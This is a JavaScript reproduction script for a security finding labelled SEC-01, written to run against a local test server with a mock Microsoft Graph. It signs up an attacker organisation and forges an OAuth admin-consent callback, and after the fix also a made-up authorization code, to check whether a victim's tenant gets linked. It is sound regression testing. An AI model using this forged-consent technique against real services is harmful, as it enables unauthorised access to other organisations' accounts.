// SEC-01 reproduction. Run ONLY against a throw-away environment with the Microsoft stand-in (api/test/mock-graph-server.mjs):
//   API_URL=http://localhost:3001/api/v1 SENTINEL_GRAPH_MOCK_URL=http://127.0.0.1:4611 node sec01-forged-consent.mjs
// An attacker organisation types a third party's tenant id, then calls the consent callback itself, as a browser would, with
// `admin_consent=True`. It never signs in to that tenant. Exit code 1: the attack worked (vulnerable). Exit code 0: it was refused.
import { randomUUID } from 'node:crypto';

const API = process.env.API_URL ?? 'http://localhost:3001/api/v1';
const call = async (path, init = {}, token) => {
  const response = await fetch(`${API}${path}`, { redirect: 'manual', ...init, headers: { 'content-type': 'application/json', ...(token ? { authorization: `Bearer ${token}` } : {}), ...(init.headers ?? {}) } });
  return { status: response.status, location: response.headers.get('location') ?? '', body: await response.json().catch(() => null) };
};
const stamp = Date.now();
const signup = async (who) => (await call('/auth/signup', { method: 'POST', body: JSON.stringify({ name: who, organizationName: `${who} ${stamp}`, email: `${who.toLowerCase()}-${stamp}@example.com`, password: 'password123' }) })).body.accessToken;

const victimTenant = `${randomUUID().slice(0, 32)}0001`;
const attacker = await signup('Attacker');

// 1. The attacker starts a connection to the victim's tenant: nothing stops it at this point, and that is expected.
const started = await call('/sentinel/connections/microsoft', { method: 'POST', body: JSON.stringify({ tenantId: victimTenant }) }, attacker);
const state = new URL(started.body.authorizationUrl).searchParams.get('state');
// 2. Without going to Microsoft at all, it calls the callback with the parameters an admin consent would have produced.
const forged = await call(`/sentinel/connections/microsoft/callback?${new URLSearchParams({ state, tenant: victimTenant, admin_consent: 'True' })}`);
let landing = forged.location;
// After the fix, the callback sends the browser to a Microsoft sign-in instead. The attacker cannot complete it: it forges the next step too,
// with an invented authorization code.
if (/\/oauth2\/v2\.0\/authorize/.test(landing)) {
  const next = new URL(landing).searchParams.get('state');
  landing = (await call(`/sentinel/connections/microsoft/callback?${new URLSearchParams({ state: next, code: 'forged-code' })}`)).location;
}
const linked = ((await call('/sentinel/connections', {}, attacker)).body?.connections ?? []).some((c) => c.tenantId === victimTenant);
console.log(JSON.stringify({ callbackLanding: landing.replace(/^https?:\/\/[^/]+/, ''), victimTenantLinkedToAttacker: linked }, null, 1));
process.exitCode = linked ? 1 : 0;
console.log(linked ? 'VULNERABLE: a third-party tenant was linked to the attacker organisation.' : 'REFUSED: the forged consent linked nothing.');
